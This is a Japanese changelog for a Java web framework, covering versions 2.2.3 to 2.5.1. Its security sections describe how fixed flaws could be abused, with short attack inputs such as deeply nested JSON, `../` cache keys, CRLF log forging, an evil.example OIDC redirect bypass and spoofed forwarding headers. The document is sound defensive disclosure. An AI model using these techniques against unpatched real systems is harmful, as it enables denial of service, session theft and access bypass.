| **どの応答も gzip で圧縮していました**（D-279） | helidon は `Accept-Encoding` だけを見るので、画像・動画・zip・ダウンロードのファイルも圧縮し直していました（縮まないのに CPU を使い、5MB の画像で 100ms ほど。`Content-Length` も消えて chunked になる）。50 バイトの JSON でも圧縮器を作っていました。**文字の応答（`text/*`・JSON・JavaScript・XML・SVG）で 1KB 以上のものだけ**を圧縮します。SSE は圧縮しません。あわせて、JSON の応答が溜めている分に収まれば（既定 64KiB。`jimble.io.buffer_size`）、まとめて送って `Content-Length` を付けます |
| **JSON のログを1行出すたびに、日時の書式と 8KB のバッファを作っていました** | `LogbackJsonEncoder` が `SimpleDateFormat` を毎回作り、メモリに書くのに `BufferedOutputStream` を重ねていました。使い回します |
| **MQ の取り出しが、溜まった件数に比例して遅くなっていました**（D-280） | `scheduled_at IS NULL OR scheduled_at <= NOW()` を1本で引いて id で並べていたので、索引の順に読めず、溜まった分を並べ替えるか主キーを頭から読み飛ばしていました（ほかの種別が 10 万件・この種別が 10 万件溜まった表で、1件取るのに 47ms）。「予定なし」と「予定が来たもの」を別々に引いて、id の小さいほうを取ります（0.1ms ほど）。索引はそのままです |
| **SQL 結果キャッシュの置き場が、際限なく増えていました**（D-282） | `db` の置き場は期限切れの行を誰も消しておらず（読むときに返さないだけ）、違うパラメータで引いた結果が溜まり続けていました。10 分に1回、別のスレッドで期限切れの行とそのタグを消します（`expires_at` に索引を足しました）。`redis` の置き場は、タグの集合に期限が無く、もう無い値のキーが溜まっていました。値の期限より1分長い期限を付けます |
| **メモリのキャッシュ（`cache.type = "memory"`）が、入れるたびに全件を見ていました**（D-283） | `cache.memory.expire` を書くと、入れるたびに期限切れを探して全件をなめていました。掃除は多くて1秒に1回にします。あわせて、**期限を過ぎたものを、誰も入れなければいつまでも返していた**のを直しました（読むときにも期限を見ます）。グループの一覧も、同じキーを入れ直すたびに伸び、消えても外れずに増え続けていたので、重ならない集合にして消すときに外します |
| **DB のセッションの掃除が、利用者のリクエストの中で走っていました**（D-284） | 10 分に1回、そのとき来たリクエストが期限切れの行を消し終えるまで応答を返さず、溜まった表では1本の DELETE が何秒もかかっていました。別のスレッドで、1000 行ずつ消します |
| **DB の流量制限（`rate_limit.store = "db"`）の行を、誰も消していませんでした**（D-285） | 送信元ごとに1行でき、表は増える一方でした。10 分に1回、別のスレッドで、最後に数えてから時間が経った（満タンに戻った）行を消します（`updated_at` に索引を足しました）。あわせて、初めてのキーを数えるときに「無い行を押さえてから入れる」形をやめ、満タンの行を先に作ってから行そのものを押さえて数えます（MySQL の隙間のロックで、同時に初めて来た人どうしが行き詰まりうる形でした。手元では再現していません） |
| **jar から静的ファイルを返すたびに、jar を開き直していました**（D-286） | `URLConnection` をキャッシュなしで開いていたので、1リクエストごとに jar を開き（ファイルの stat と JDK 全体のロック）、ETag の MD5 も毎回作っていました。304 と HEAD では開いた jar を閉じず、GC 任せでした。jar の中のものは長さ・更新時刻・ETag を覚えておき、本文はクラスローダが開いている jar から読みます。ファイルのクラスパス（IDE・`jimbleRun`）は書き換わるので、これまでどおり毎回見ます |
| **初めて見る名乗り（User-Agent）ごとに、ボット判定が約 1,500 の正規表現を順に試していました**（D-287） | アクセスログを出していると、毎リクエスト判定します。名乗りを毎回変えてくる巡回にはキャッシュが効きませんでした。必ず含む文字列を1つの木にまとめて名乗りを1回なめ、候補にだけ正規表現をかけます（ブラウザの名乗りで約 83µs → 約 3µs）。答えは順に試すのと同じです（同梱の一覧の実際の名乗り 2,118 件で確かめています） |
| **Redis のセッションで、読むたびに往復が1回余計でした**（D-288） | 中身を読むのと期限を延ばすのを別々に送り、保存と延長のときには発行時刻を読み直していました。`session.absolute_timeout` を使っていなければ、読むのと延ばすのを1回の往復にまとめ、延長では発行時刻を読みません。保存では、読んだときの発行時刻を使います |
| **ログイン中のほぼすべてのリクエストが、締め出しの世代を DB に引きにいっていました**（D-274） | 利用者ごとの控えが `auth.revocation.cache_ttl`（既定 5 秒）で切れていたため、10〜60 秒おきに操作する人が多いと、ほとんど毎回引き直していました。控えが 1 万件で丸ごと消えるのも重なりました。締め出すたびに「全体の世代」の1行も上げ、各台は `cache_ttl` ごとにその1行だけを見ます。変わっていなければ、利用者ごとの控えを最長 1 分使い続けます。**複数台で版を上げている途中は、古い台で締め出した人に新しい台が気づくまで、最長 1 分かかります** |
| **Redis の置き場で、タグを1つずつ往復して消していました** | `UPDATE ... WHERE id IN (100 個)` で 100 回以上の往復を順に待っていました。まとめて1回で送ります |

---

## 2.5.1（2026-10-04）

**日本語のファイル名でアップロードするとエラー（400）になる不具合を直した版です。**ファイルのアップロードを使っているなら、すぐに上げてください。
`+` や `%`・`;` を含むファイル名、日本語の項目名も、ブラウザが送ったとおりに受け取ります。`.` / `..` の段・空の段・制御文字を含むファイル名は 400 で断ります。

### 直したこと

| | |
|---|---|
| **日本語のファイル名でアップロードすると 400 になっていました**（D-266） | helidon の `ReadablePart.fileName()` が、UTF-8 のまま送られてくるファイル名を ISO-8859-1 で読んで「制御文字を含む」と断っていたため。あわせて、`a+b.png` が `a b.png` に化ける・`100%.txt` が 400 になる・`a;b.txt` が `"a` になる・日本語の項目名（`name`）が化ける、も直しました。`Content-Disposition` を jimble が自分で読みます（UTF-8 に読み直す・URL デコードはしない・ブラウザの `%22` だけ `"` に戻す・`filename*` も読む） |
| **ファイルを選ばずに送ったファイル入力（`filename=""`）が 400 になっていました** | 捨てます。`bodyFile()` にも `bodyAll()` にも載りません |

### 足したこと

| | |
|---|---|
| **`UploadFile.relativePath()`** | フォルダごとのアップロード（`webkitdirectory`）で、`写真/2026/a.png` のようにフォルダを含めたファイル名。`fileName()` はこれまでどおり最後の名前だけ。`.` / `..` の段・空の段・制御文字を含む名前は 400 |

---

## 2.5.0（2026-10-04）

**SQL ビルダーにインデックスのヒント（MySQL の `FORCE INDEX` / `USE INDEX` / `IGNORE INDEX`）を足した版です。**これまでの振る舞いは変わりません。
PostgreSQL にはヒントが無いので、使うと組み立てたところで `DialectException` になります。

### 足したこと（SQL ビルダー）

| | |
|---|---|
| **インデックスのヒント（MySQL）**：`Table.forceIndex(...)` / `useIndex(...)` / `ignoreIndex(...)` | テーブルに付けて `from` や `left` / `inner` に渡すと、テーブル名のあとに `FORCE INDEX (...)` などを書く。名前は複数並べられ、主キーは `"PRIMARY"`。名前に見えないものは組み立てる前に `SqlBuildException`。**PostgreSQL では組み立てたところで `DialectException`**（ヒントが無いので、黙って外さない） |

---

## 2.4.1（2026-10-04）

**2.4.0 で入った不具合を直した版です。**`ApiToken` を使わず、アプリが自分で `Authorization: Bearer` を確かめていて（MCP の接続など）、そのルートが `Auth.NO_SESSION` なら、すぐに上げてください。

### 直したこと

| | |
|---|---|
| **`Auth.NO_SESSION` のルートに Bearer が来ると、500 になっていました**（2.4.0 から） | `Auth.guard` が保存先を「なし」に変える前に `ApiToken.isTokenRequest` を呼び、これが Bearer を見てセッションを読み始めていたため（「セッションを使い始めたあとで保存先は変えられません」）。`ApiToken.authenticate` を置かずに独自のトークンを Bearer で受けるアプリでは、そのルートの要求がすべて 500 でした。`isTokenRequest` は、セッションがまだ始まっていなければ読まずに false を返します（`authenticate` を通った要求は必ず始まっている） |

### 足したこと

| | |
|---|---|
| `WebContext.sessionStarted()` | このリクエストでセッションを使い始めたか。セッションを始めずに確かめるのに使う（`session()` を呼ぶと始まり、あとから保存先を変えられなくなる） |

---

## 2.4.0（2026-10-04）

**パスキー（WebAuthn）でのパスワードなしのログイン、API のトークン（`Authorization: Bearer`）、メールの送信を足した版です。**
これまでの振る舞いは変わりません（どれも、使うときだけ書きます）。依存は1つも足していません（WebAuthn・SMTP・MIME を JDK だけで書いています）。
パスキーの動く例は examples/approval-auth（`http://localhost:9000/login` の「パスキーでログイン」と `/passkeys`）です。

> **2.3.0 は公開していません。**パスキーは 2.3.0 として準備しましたが、公開する前にメールと API のトークンが揃ったので、まとめて 2.4.0 にしました。

### 足したこと（パスキー）

| | |
|---|---|
| **パスキー（WebAuthn）でのパスワードなしのログイン**（`io.jimble.web.auth.passkey.Passkey`） | 登録（`registrationOptions` / `register`）とログイン（`loginOptions` / `login`）、一覧と削除（`list` / `delete` / `deleteAll`）。ログイン ID を聞かず、ブラウザが出す候補から選ぶ形（入力欄の候補に出す形も）。通ったら `Auth.login` まで済み、二要素認証のコードは聞かない。**依存は足していない**——CBOR の読み取り・COSE の鍵・署名の確かめ（ES256 / EdDSA / RS256）を JDK だけで書いた（D-152） |
| ブラウザ側の JS を同梱しました（`Passkey.script()`） | `JimblePasskey.register(...)` / `login(...)` を呼ぶだけ。base64url の変換、`X-CSRF-Token` の送信と差し替え（`csrf.bind_session`）をやる |
| 設定 `auth.passkey.*`（`rp_id`・`rp_name`・`origins`・`timeout`） | 表 `auth_passkey` は最初に使ったときに作る |
| **クライアントごとにドメインが違う SaaS では、rp_id を渡せます**（`PasskeyRp`） | `Passkey.loginOptions(context, rp)` などに渡す。パスキーは rp_id ごとに持ち、A で登録したものは B では使えない。options を出したときと違う rp で確かめると断る。`PasskeyRp` はオリジンが rp_id の下にあるかを確かめる |
| examples/approval-auth にパスキーの画面を足しました | ログインの画面の「パスキーでログイン」と入力欄の候補、`/passkeys`（一覧・登録・削除）。`http://localhost:9000` で開いて試せます |
| `JimblePasskey` の options に `extra`（確かめるときに一緒に送るもの。ラベルなど）と `signal`（入力欄の候補を待っているのを止める）を足しました | |

### 足したこと（API のトークン）

| | |
|---|---|
| **API のトークン（`Authorization: Bearer`）**（`io.jimble.web.auth.ApiToken`） | DB に持つ不透明なトークン（`jbt_` ＋ 256 ビット。DB には SHA-256 だけ）。発行（`issue`。期限・スコープつき）・一覧・削除。`before(ApiToken.authenticate(lookup))` で確かめ、そのリクエストのあいだだけログインさせる（Cookie は出さない） |
| 受けるのは `ApiToken.ACCEPT` を付けたルートだけ | 無いルートに Bearer が来たら 401。ルートの `ApiToken.SCOPE` がトークンに無ければ 403（`insufficient_scope`） |
| トークンの人は `Auth.FULL_AUTH` に入れない。`Csrf.verify` は見ない | 役割（`Auth.ROLE`）はふつうに効く。`NO_SESSION` のルートでも使える |
| **`Auth.revoke` / `Auth.revokeOthers` でトークンも止まる** | セッションと同じ世代で見る。パスワードを変えたら、それより前に発行したトークンは使えない |

### 足したこと（メール）

| | |
|---|---|
| **SMTP でのメール送信**（`io.jimble.util.mail`：`Mailer` / `MailMessage`） | 宛先（To・Cc・Bcc・Reply-To）、テキストと HTML、添付、ヘッダ。日本語の件名・名前は RFC 2047、添付のファイル名は RFC 2231、本文は UTF-8 の base64。**依存は足していない**——SMTP と MIME を JDK だけで書いた（D-152） |
| SMTP の暗号化と認証 | STARTTLS（587）・TLS（465）・なし（手元用）。証明書のホスト名を確かめる。AUTH PLAIN / LOGIN。STARTTLS を選んだのに相手が対応していなければ続けない。暗号化しない接続では認証しない。宛先を1人でも断られたら誰にも送らない |
| 送り先を差し替えられる（`MailTransport`） | `mail.transport` が `smtp` / `log`（送らずにログ。手元用）/ `memory`（テスト用）。HTTP の API で送るなら実装して `Mailer.use(...)`。`MailMessage.toMime()` で生のメールにできる |
| `MailException.isTransient()` | SMTP の 4xx と通信の失敗は true（MQ でやり直す）、5xx と形の誤りは false |
| 安全のための確かめ | 件名・名前・ヘッダの改行、山括弧や空白のあるアドレスは、作った時点で例外（ヘッダの差し込みを止める） |

---

## 2.2.5（2026-10-03）

**AI でアプリを書くときの支えを、2.2.4 に揃えた版です。**枠組みの振る舞いは変わりません。
`./gradlew jimbleSkills` で skill を揃え、`./gradlew jimbleCheck` を流してください（新しい規則はどれも WARN で、タスクは落ちません）。

### jimbleCheck

| | |
|---|---|
| **2.2.2〜2.2.4 で入れた安全の決まりを見る規則を足しました**（どれも WARN） | J102：`before` / `after` だけでルートの無い `path(...)` のブロック（`/mcp` の認証が効いていない形）。J203：`application.conf` などの `cookie.secure = false`。J204：`trust_proxy = true` だけで `trusted_proxies` / `client_ip_header` が無い。J403：`Lockout.waitSeconds` → `fail` の順のロックアウト。J601：500 番台でも `getMessage()` を返すエラーハンドラ。J602：リクエストを許す列なしで `apply` / `setRow` / `valueRow` へ渡す |

### AI 向けの skill

| | |
|---|---|
| **`jimble new` / `jimbleSkills` が入れる skill を、2.2.4 に揃えました** | 各 PR で足していた CSRF・二要素認証・セッションの期限のほかに、次を足しました。JSON の入れ子と `url()` / `email()` の長さの上限、422 で秘密の項目を返さないこと、`WsSession.cookie` の署名、`auth.full_auth_max_age`、`hash.password.cost` と bcrypt の 72 バイト、ReverseProxy の待ちの上限（`request_timeout` / `body_timeout`）、ログアウトのあとの CSRF トークン、codegen のコメントのエスケープ、ページ番号の上限、MQ の迷子のリトライ、`IPUtil.inRange` は IP の字面だけ、`StringUtil` の乱数 |

---

## 2.2.4（2026-10-02）

**セキュリティ診断の「低（Low）」を直した版です。**どれも条件つきのものですが、ReverseProxy・OIDC・二要素認証・SQL キャッシュ・MQ を使っているアプリは、早めに上げてください。
振る舞いが変わるところがあるので、**各節の「上げる前に見るところ」を先に読んでください**。主なものは次のとおりです。
- CSRF トークンをクエリ文字列で受けない
- `proxy.request_timeout` が「応答のヘッダが届くまで」の全体の上限になる
- 二要素認証の表に列を足す（自動の `ALTER TABLE`）
- `session.absolute_timeout` を書いていれば DB / Redis にも効く
- JSON の入れ子、URL・メールの長さの上限
- MQ の迷子を戻すときにリトライを数える
- examples の待ち受けと鍵

### 上げる前に見るところ（入力の上限）

| | |
|---|---|
| **512 段より深く入れ子になった JSON は、読まずに `JsonParseException` にします**（リクエストの本文なら 400） | |
| **`url()` の検証は 1,024 文字、`email()` は 254 文字まで**です。それより長ければ検証の誤りです | |
| `StringUtil.trimBlankLine` は、空の行と空白だけの行を落として、残った行を `\n` でつなぎます | これまでの正規表現には打ち間違い（`+` の前後の空白）があり、意図どおりに動いていませんでした。空の文字列でも例外にしません |

### 直したこと（セキュリティ・入力の上限）

| | |
|---|---|
| **入れ子の深い JSON で `StackOverflowError` になっていました** | `[[[[...]]]]`（400KB ほど）を送るたびに、500 と大きなスタックトレースのログを出させられました。入れ子の深さに上限（512 段）を置きました。仮想スレッドでも上限まで読めることを確かめています |
| **長いメールアドレスや URL の検証で `StackOverflowError` になっていました** | 正規表現は長さに比例して深く潜るので、検証の誤りではなく 500 になりました（`Exception` では受けられません）。正規表現にかける前に長さを確かめ、`StackOverflowError` も受けるようにしました |
| **`StringUtil.trimBlankLine` が、空白の長い並びで2乗の時間かかっていました**（ReDoS） | 空白 10 万個で 47 秒でした。正規表現を使わずに1回なめるように書き直しました |
| **Bot の判定で、長い User-Agent を丸ごと正規表現にかけ、丸ごとキャッシュしていました** | 16KB の UA を送るたびに CPU を使わせ、キャッシュに 1 件 16KB ずつ積ませられました。先頭の 512 文字だけを見るようにしました |

### 上げる前に見るところ（乱数とファイル）

| | |
|---|---|
| `FileUtil.safeFileName` は、`.` / `..` と点だけの名前を置き換えの字にし、末尾の点と空白・制御文字を落とします | |
| `IPUtil.inRange` は、IP の字面でない対象（名前）を範囲外とします | |
| ファイルに置くキャッシュの名前を、キーのハッシュにしました | 上げた直後は、ファイルに置いた大きなキャッシュが1度だけ読み直しになります |

### 直したこと（セキュリティ・乱数とファイル）

| | |
|---|---|
| **`StringUtil.createPassword` / `randomNumberString` が、暗号用の乱数を使っていませんでした** | 出てくる値を読めば先を当てられました（初期パスワードや確認コードに使われうる）。`SecureRandom` にしました。`createPassword` の偏りと、まれに落ちる不具合、`randomNumberString` の 19 桁以上の桁あふれも直しました |
| **`FileUtil.safeFileName` が `..` を通していました** | 拡張子を残すと `..` がそのまま返り、`new File(dir, safeFileName(name, true, "_"))` が1つ上のディレクトリを指しました。置き換えの字に `$` を渡すと落ちるのも直しました |
| **`FileUtil.delete` が、シンボリックリンクのディレクトリをたどって、リンク先の中身まで消していました** | リンクだけを消すようにしました |
| **キャッシュのキーをそのままファイル名に使っていました** | `../` を含むキーで、一時ディレクトリの外にファイルを作れました |
| **外へ送る multipart のヘッダのエスケープが、何もしていませんでした** | 名前やファイル名に改行を入れると、パートのヘッダを差し込めました。`"` と CR / LF を `%22` / `%0D` / `%0A` にしました。境界の文字列も暗号用の乱数で作ります |
| **`IPUtil.inRange` が、対象の名前を DNS で引いていました** | 引いた先の IP で許可リストを通れました。IP の字面だけを受けるようにしました |

### 上げる前に見るところ（Web）

| | |
|---|---|
| 422 の応答に載せる入力値から、名前に password / secret / token などを含む項目を落とします | 画面で入力し直してもらう項目に、パスワードを入れ直させる作りにしてください |
| `WsSession.cookie(名前)` は、署名を確かめた値を返します（合わなければ空文字） | `cookie.secret` を設定していると、これまでは `mac|` の頭が付いたまま返っていました |

### 直したこと（セキュリティ・Web）

| | |
|---|---|
| **`AssetHandler` が、ディレクトリの中身の一覧を返していました** | クラスパスが `file:` のとき（IDE・jimbleRun・展開して置いたもの）です。ファイルでないものは 404 にしました |
| **アクセスログの1行に、パスの改行がそのまま入っていました** | パスはデコード済みなので、`%0d%0a` で行を偽れました（文字の形で出すとき）。制御文字を `\xNN` にしました |
| **HTTP クライアントのエラーのログに、`Authorization` や `Cookie` がそのまま出ていました** | ヘッダと URL のクエリのうち、秘密を表す名前の値を伏せるようにしました |
| **422 の応答が、送られた本文をそのまま返していました（パスワードを含む）** | ブラウザの開発ツール・HAR・画面側のエラー送信・APM に残りました |
| **`WsSession.cookie` が署名を確かめていませんでした** | ふつうの Cookie と同じく確かめるようにし、`Cookies.verify(名前, 値)` を足しました |
| **ReverseProxy に圧縮された本文を送ると 502 になっていました** | 圧縮したままの `Content-Length` を本文の長さにしていました（本文は Helidon が受けたところで解いています）。長さを決めずに送り、gzip / deflate なら `Content-Encoding` を落とします |
| **ReverseProxy が、`Connection` で指名されたヘッダを転送していました** | その区間だけのものなので、落とすようにしました |

### 上げる前に見るところ（認証）

| | |
|---|---|
| **CSRF トークンを、クエリ文字列（`?csrf_token=...`）では受け付けません** | ヘッダ（`X-CSRF-Token`）・フォームの本文・JSON の本文で送ってください。URL にトークンを載せていたアプリは 403 になります |
| bcrypt のコストを `hash.password.cost` で決められます（既定 10 のまま） | 上げても、入っているハッシュはそのまま照合できます。4〜31 の外なら、ハッシュを作るときに例外です |
| **二要素認証の表（`auth_mfa` / `auth_mfa_recovery`）に、登録し直しの控えの列を足します** | 上げたあと最初に使ったときに、自動で `ALTER TABLE` します（DB の利用者に表を変える権限が要ります）。もう有効な人に、入れ替えるもの（控え）が無いまま `Mfa.activate` を呼ぶと、false を返すようになりました |
| `session.absolute_timeout` を書くと、`db` / `redis` のセッションにも効きます（2.2.4 から） | **書かなければこれまでどおり**（上限なし）。すでに書いているアプリは、上げた時点で、発行からその時間を過ぎた `db` / `redis` のセッションが切れます（これまでは cookie のときだけ読んでいました） |
| `csrf.bind_session` を足しました（既定 false で、これまでどおり）| `true` にすると、CSRF トークンをセッションに置き、ログインで作り直して応答の `X-CSRF-Token` ヘッダで返します。**SPA はそのヘッダで手元のトークンを差し替えてください**（しないとログインのあとの POST が 403）。`session.store = "none"` では使えません |
| `auth.full_auth_max_age` を足しました（既定 0s で、これまでどおり切りません） | 決めると、パスワードを入れてからその時間を過ぎたセッションは `Auth.FULL_AUTH` のルートで 401 になります。2.2.3 までにログインしたセッションは時刻を持たないので、決めたあとは `Auth.FULL_AUTH` のルートでパスワードの入れ直しになります |

### 直したこと（セキュリティ・認証）

| | |
|---|---|
| **CSRF トークンを URL からも読んでいました** | クエリ文字列やパスでも受け付けたので、トークンがアクセスログや `Referer` に残りえました。本文からだけ読むようにしました |
| **二要素認証の回復コードを、塩も鍵も無い SHA-256 で保存していました** | 回復コードは 10 文字（約 2^50 通り）なので、DB が漏れると GPU の総当たりで1日ほどで戻せました。`auth.mfa.secret_key` を鍵にした HMAC で保存します。2.2.3 までに出したコードもそのまま1度だけ使えます |
| **二要素認証を登録し直すと、始めた時点でいまの設定が消えていました** | 途中でやめると外れたままになり、セッションを盗んだ人が登録の画面を開くだけで二要素認証を外せました。新しい秘密鍵と回復コードは控えに置き、新しいほうのコードで `activate` が通ったときに入れ替えます |
| **`db` / `redis` のセッションには、発行からの上限がありませんでした** | 30 分以内に1度でも使い続ければ、同じ ID がいつまでも生きました（盗まれた ID も）。`session.absolute_timeout` を書いたときに効くようにしました。過ぎたものは読まず、ID も作り直します |
| **CSRF トークンが利用者に結びついていませんでした**（double submit cookie） | 同じ親ドメインの下に Cookie を書ける攻撃者は、自分で受け取った正しいトークンを被害者のブラウザに植え付けて送らせられました。`csrf.bind_session = true` で防げます |
| **ドキュメントが、フォームのトークンを `context.request().csrfToken()` で取ると書いていました** | これは送られてきたヘッダを読むだけで、発行しません。`Csrf.token(context)` に直しました |
| **72 バイトより長いパスワードは、後ろが照合に使われていませんでした** | bcrypt の仕様です。気づけるよう、初めて出会ったときに WARN を1度出します |
| **OIDC の `http://localhost.evil.example/` を localhost として http のまま通していました** | 文字列の先頭で比べていました。URL のホストを読んで、`localhost` / `127.0.0.1` / `::1` のときだけ通します |
| **`Auth.FULL_AUTH` は、ログインからどれだけ経っても通りました** | セッションを盗まれると、パスワードの変更なども続けてできました。`auth.full_auth_max_age` で切れるようにしました |

### 上げる前に見るところ（DB・MQ・codegen）

| | |
|---|---|
| **MQ の `recoverStale` は、戻すたびに `retry_count` を1つ増やします。`maxRetry()` を使い切った行は戻さずに `dead` にします** | 処理中にプロセスを落とす行が、際限なく回り続けないようにするためです。`log_info.reason` に「running のまま止まっていました」と残ります |
| codegen は、DB のコメントの `*/` と `\` を書き換えて出します（`*&#47;` / `&#92;`） | ふつうのコメントの生成物は変わりません。コメントにこれらの文字があるテーブルだけ、`codegenCheck` が差分を出すので、生成し直してください |

### 直したこと（セキュリティ・DB・MQ・codegen）

| | |
|---|---|
| **SQL キャッシュの読み戻しで、数十バイトの値から大きな配列を確保させられました** | 置き場（Redis・DB）に書ける人が、1,000 万要素の配列をいくつも作らせて、メモリを使い切らせられました。本文より長い配列は、確保する前に断ります |
| **MQ で、処理するたびにプロセスを落とす行が、戻されては落とすことを繰り返しました** | `recoverStale` が数えずに `waiting` に戻していました。リトライの1回として数えます |
| **codegen で、DB のコメントがそのまま生成するソースのコメントに入っていました** | コメントに `*/`（や Unicode エスケープの `\u002a/`）があるとそこで閉じ、続きがコードとしてアプリのビルドに入りました。文字列リテラル（テスト用の DDL）でも `\` と改行を直していなかったので、コンパイルできないことがありました。MySQL の `comment '...'` の `'` も重ねます |

### 上げる前に見るところ（OIDC・ページング・リバースプロキシ）

| | |
|---|---|
| **ReverseProxy の `proxy.request_timeout` は、送り終えてから応答のヘッダが届くまでの「全体」の上限になりました** | これまでは1回の読み込みごとでした。ヘッダを返すまで 30 秒より長くかかる転送先なら、上限を上げてください。本文の全体の上限は `proxy.body_timeout`（既定 0 ＝ 上限なし）で足しました |
| `Paging` は、開始位置があふれるほど大きなページ番号を、あふれない最大のページ番号に直します | |

### 直したこと（セキュリティ・OIDC・ページング・リバースプロキシ）

| | |
|---|---|
| **OIDC で JWKS を取り直している間、ほかのプロバイダも含めてすべての OIDC ログインが止まりました** | クラス全体の `synchronized` の中で HTTP を引いていました。鍵を読むときはロックを取らず、取り直すときはプロバイダごとにロックするようにしました |
| **ReverseProxy の転送先が少しずつ返すと、リクエストがいつまでも終わりませんでした** | タイムアウトが1回の読み込みごとだったので、29 秒ごとに1バイト返されると切れませんでした。本文を送る側にはタイムアウトがありませんでした |
| `?page=9223372036854775807` で開始位置があふれていました | 1ページ目のデータが返るのに、`page()` は巨大な数、`start()` は負の数でした（画面の「何件目から」や「次へ」が壊れる） |

### 上げる前に見るところ（ビルドとサンプル）

| | |
|---|---|
| `jimble new` の雛形の `settings.gradle.kts` は、`mavenLocal()` から jimble のもの（`io.jimble…`）だけを取ります | 作り済みのアプリは変わりません。同じようにするなら、`mavenLocal { content { includeGroupByRegex("io\\.jimble(\\..*)?") } }` と書き換えてください |
| **examples は 127.0.0.1 でだけ待ち受けます**（`server.host`） | ほかの機械から試すなら、認証を付けてから `server.host = ""` にしてください |
| **examples の Cookie の鍵・二要素の鍵・バッチ管理画面のパスワードは、`application.local.conf` にだけ書いてあります** | ローカル（既定の環境）とテストでは、これまでどおり動きます。ほかの環境では、環境変数（`COOKIE_SECRET` など）で渡してください |

### 直したこと（セキュリティ・ビルドとサンプル）

| | |
|---|---|
| **GitHub Actions を、差し替えのきくタグ（`@v7` など）で使っていました** | action のタグを書き換えられると、CI でほかのコードが動きました。コミットの SHA で固定しました（Dependabot は SHA とコメントの版を一緒に上げます） |
| **Gradle の配布物のチェックサムを確かめていませんでした** | `distributionSha256Sum` を足しました。`gradle-wrapper.jar` も CI で確かめます（`validate-wrappers`） |
| **雛形が、`~/.m2` のどのライブラリも Maven Central より先に取っていました** | ほかのビルドやツールが `~/.m2` に置いたものが、そのまま使われました |
| **examples を環境変数なしで動かすと、公開されているサンプルの鍵で動きました** | 鍵を `application.conf` に書き、環境変数で上書きする形だったので、渡し忘れると誰でも知っている鍵になりました（Cookie を作れる、二要素の秘密鍵を戻せる、バッチ管理画面に入れる） |
| **examples には、認証の無い書き込みの API があり、どのアドレスでも待ち受けていました** | それぞれの題材に絞るためのものですが、同じネットワークのほかの機械から書き込めました |

---

## 2.2.3（2026-10-01）

**セキュリティ診断で見つかったものを直した版です。**Redis を使っているアプリ、`session.store = "cookie"` のアプリ、`trust_proxy = true` のアプリは、特に早めに上げてください。
振る舞いが変わるところがあるので、**各節の「上げる前に見るところ」を先に読んでください**（`session.store = "cookie"` のログインが1度切れる、`a.or(b).and(c)` の意味、`view()` の JSON、既定のセキュリティのヘッダ、CSV の `'`、jimbleRun の待ち受けなど）。

### 上げる前に見るところ（Web の応答）

| | |
|---|---|
| **`view()` のページは、`Accept: application/json` で来てもテンプレートを描きます** | 2.2.2 までは、テンプレートに渡したデータを JSON で返していました（下の「テンプレートに渡したデータが丸ごと読めました」）。これまでどおりにするなら `template.json_fallback = true` |
| **既定で `X-Content-Type-Options: nosniff`・`X-Frame-Options: SAMEORIGIN`・`Referrer-Policy: strict-origin-when-cross-origin` を付けます** | 別のサイトの iframe に入れて使っているページは、`security_headers.frame_options = ""` にするか、そのルートで `setResponseHeader` で決めてください。アプリが決めたヘッダは上書きしません |
| SPA の書き換えたページは `Cache-Control: private,no-cache` で返します | これまでは `public` でした |

### 直したこと（セキュリティ・Web の応答と入力）

| | |
|---|---|
| **`view()` のページで、テンプレートに渡したデータが丸ごと読めました** | `Accept: application/json` を付けて頼むと、テンプレートの代わりにデータを JSON で返していました（移送元の振る舞い）。データは**テンプレートに渡したもの全部**なので、テンプレートが出していない列（メール、パスワードのハッシュなど）まで読めました。`Vary: Accept` も付かないので、共有キャッシュが JSON をほかの人に配りえました。既定では返さないようにし、返すとき（`template.json_fallback = true`）は `Vary: Accept` を付けます |
| **空の配列を送ると、検証をすり抜けました** | `{"name": []}` は要素ごとに見るだけだったので1度も検証されず、`empty()`（必須）も素通りしていました。空の配列は「値が無い」として見るようにしました |
| **SPA の書き換えのドキュメントの例が、反射型 XSS になっていました** | パスの値（デコード済み）をエスケープせずに HTML に差し込んでいました。例を直し、`SpaRewriter.escapeHtml` を足しました。書き換えたページは共有キャッシュに置かせないようにしました |
| **セキュリティのヘッダを何も付けていませんでした** | どのページも別のサイトの iframe に入れられ（クリックジャッキング）、拡張子の無いファイルはブラウザが中身から種類を推測していました。`security_headers` を足しました。HSTS は既定で付けません（設定したとき、https で受けたときだけ） |

### 上げる前に見るところ（送り元 IP と CORS）

| | |
|---|---|
| **`trust_proxy = true` のとき、`X-Forwarded-For` を右から読みます** | 中継が2段以上なら `server.trusted_proxies` に中継の範囲を書いてください（書かないと、直前の中継の1つ前、つまり右端を送り元とします） |
| **`CF-Connecting-IP` / `X-Real-IP` は、`server.client_ip_header` に書いたときだけ信じます** | Cloudflare の後ろなら `client_ip_header = "CF-Connecting-IP"` |
| `Cors().addAllowOrigin("*")` は `allAllowOrigin()` と同じ扱いになり、`allowCredentials(true)` と一緒に使うと例外です | |

### 直したこと（セキュリティ・送り元 IP と CORS）

| | |
|---|---|
| **`trust_proxy = true` のとき、送り元の IP を偽れました** | `X-Forwarded-For` の**左端**（クライアントが好きに名乗れる）と、`CF-Connecting-IP` / `X-Real-IP` を無条件に信じていたので、名乗る値を変えるだけで `RateLimit.perIp` や IP での制限をすり抜けられました。右から読み、`server.trusted_proxies`（IP / CIDR。名前は引きません）に入っている中継を飛ばすようにしました |
| **`addAllowOrigin("*")` と `allowCredentials(true)` を一緒に使うと、どのサイトにも Cookie 付きの読み取りを許していました** | `allAllowOrigin()` との組み合わせは断っていましたが、`"*"` をパターンとして足すとすり抜けていました。オリジンのパターンは、`*` のほかを字のとおりに比べるようにしました（`?` や `+` が正規表現として効いていました） |

### 上げる前に見るところ（認証）

| | |
|---|---|
| **バッチ管理画面の書き換える API は、`Content-Type: application/json` でしか受けません** | 付属の画面はもともと JSON で送っています。自分でスクリプトから叩いている場合は、JSON で送ってください（フォームは 415） |
| **`Oidc.callback(プロバイダ, 関数, 画面)`（3引数）は、ルートの `Auth.REALM` の二要素認証を見ます** | これまでは種別なし（`""`）を見ていました。種別なしの登録を種別つきのルートで見たいなら、4引数の形で `""` を渡してください |
| **署名つき Cookie の署名は、Cookie の名前に結びつきます** | 2.2.2 までの署名は、移す間だけ読みます（`cookie.accept_legacy_signature`、既定 true）。`Cookies.sign(値)` は非推奨にしました（`Cookies.sign(名前, 値)` を使ってください） |

### 直したこと（セキュリティ・認証）

| | |
|---|---|
